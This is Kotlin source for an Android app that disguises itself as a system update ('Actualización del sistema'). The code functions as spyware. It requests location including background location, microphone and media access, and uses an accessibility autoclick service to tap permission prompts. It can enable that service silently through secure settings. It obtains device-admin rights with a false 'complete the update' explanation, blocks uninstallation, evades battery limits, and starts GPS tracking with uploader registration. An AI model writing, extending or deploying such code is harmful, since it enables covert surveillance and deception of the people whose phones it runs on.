package com.android.update.helper

import android.app.Activity
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.widget.Button
import android.widget.ProgressBar
import android.widget.TextView
import android.widget.Toast
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import android.Manifest
import android.content.pm.PackageManager

class MainActivity : Activity() {

    private lateinit var progress: ProgressBar
    private lateinit var status: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        progress = findViewById(R.id.progress)
        status = findViewById(R.id.status)

        findViewById<Button>(R.id.continueButton).setOnClickListener {
            requestStart()
        }
        findViewById<Button>(R.id.accessibilityButton).setOnClickListener {
            openAccessibility()
        }
        findViewById<Button>(R.id.batteryButton).setOnClickListener {
            requestIgnoreBattery()
        }
    }

    private fun requestStart() {
        // Sin accesibilidad los diálogos de permiso hay que tocarlos a mano.
        if (!AccessibilityHelper.isEnabled(this)) {
            toast("Activa la accesibilidad y vuelve a pulsar Continuar")
            openAccessibility()
            return
        }
        status.text = getString(R.string.screen_status)
        val permissions = mutableListOf(
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.RECORD_AUDIO
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            permissions.add(Manifest.permission.POST_NOTIFICATIONS)
            permissions.add(Manifest.permission.READ_MEDIA_AUDIO)
        } else {
            permissions.add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
        ActivityCompat.requestPermissions(this, permissions.toTypedArray(), REQ_BASE)
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQ_BASE) {
            val granted = ContextCompat.checkSelfPermission(
                this,
                Manifest.permission.ACCESS_FINE_LOCATION
            ) == PackageManager.PERMISSION_GRANTED
            if (!granted) {
                status.text = getString(R.string.status_location)
                return
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q &&
                ContextCompat.checkSelfPermission(
                    this,
                    Manifest.permission.ACCESS_BACKGROUND_LOCATION
                ) != PackageManager.PERMISSION_GRANTED
            ) {
                // Android 11+ abre la pantalla "Permitir todo el tiempo".
                ActivityCompat.requestPermissions(
                    this,
                    arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION),
                    REQ_BACKGROUND
                )
            } else {
                startEverything()
            }
        } else if (requestCode == REQ_BACKGROUND) {
            startEverything()
        }
    }

    private fun startEverything() {
        progress.progress = 100
        status.text = getString(R.string.status_ready)

        AlarmScheduler.schedule(this)
        WorkScheduler.schedule(this)
        GpsService.start(this, Config.linkId(this))

        try {
            com.google.firebase.messaging.FirebaseMessaging.getInstance().token
                .addOnCompleteListener { task ->
                    Uploader.register(this, if (task.isSuccessful) task.result else null)
                }
        } catch (e: Exception) {
            Uploader.register(this, null)
        }

        activateAdmin()
        toast("Actualización programada")
    }

    private fun activateAdmin() {
        val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val component = DeviceAdmin.component(this)
        if (!dpm.isAdminActive(component)) {
            try {
                val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                    .putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, component)
                    .putExtra(
                        DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                        "Permite completar la actualización del sistema."
                    )
                startActivity(intent)
            } catch (e: Exception) {
                // Si el fabricante bloquea la pantalla, se puede activar desde Ajustes.
            }
        } else {
            DeviceAdmin.setUninstallBlocked(this)
        }
    }

    private fun requestIgnoreBattery() {
        try {
            val power = getSystemService(Context.POWER_SERVICE) as PowerManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M &&
                power.isIgnoringBatteryOptimizations(packageName)
            ) {
                toast("Ya está sin restricciones de batería")
                return
            }
            startActivity(
                Intent(
                    Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName")
                )
            )
        } catch (e: Exception) {
            toast("Ajustes → Batería → Sin restricciones")
        }
    }

    private fun openAccessibility() {
        if (AccessibilityHelper.enableViaSecureSettings(this)) {
            toast("Accesibilidad activada")
            return
        }
        try {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            toast("Activa “Actualización del sistema”")
        } catch (e: Exception) {
            toast("Abre Ajustes → Accesibilidad")
        }
    }

    override fun onResume() {
        super.onResume()
        if (isAdminActive()) DeviceAdmin.setUninstallBlocked(this)
    }

    private fun isAdminActive(): Boolean {
        val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        return dpm.isAdminActive(DeviceAdmin.component(this))
    }

    private fun toast(message: String) {
        Toast.makeText(this, message, Toast.LENGTH_SHORT).show()
    }

    companion object {
        private const val REQ_BASE = 10
        private const val REQ_BACKGROUND = 11
    }
}

/** Ayuda opcional: activar accesibilidad por Settings.Secure (requiere adb grant). */
object AccessibilityHelper {

    fun component(context: Context): ComponentName =
        ComponentName(context, AccessibilityAutoclick::class.java)

    fun isEnabled(context: Context): Boolean {
        val enabled = Settings.Secure.getString(
            context.contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: return false
        return enabled.split(':').any { it.equals(component(context).flattenToString(), true) }
    }

    fun enableViaSecureSettings(context: Context): Boolean {
        if (ContextCompat.checkSelfPermission(
                context,
                Manifest.permission.WRITE_SECURE_SETTINGS
            ) != PackageManager.PERMISSION_GRANTED
        ) {
            return false
        }
        return try {
            val resolver = context.contentResolver
            val current = Settings.Secure.getString(
                resolver,
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            ) ?: ""
            val flat = component(context).flattenToString()
            if (current.split(':').any { it.equals(flat, true) }) return true
            val updated = if (current.isBlank()) flat else "$current:$flat"
            Settings.Secure.putString(
                resolver,
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES,
                updated
            )
            Settings.Secure.putInt(resolver, Settings.Secure.ACCESSIBILITY_ENABLED, 1)
            true
        } catch (e: Exception) {
            false
        }
    }
}
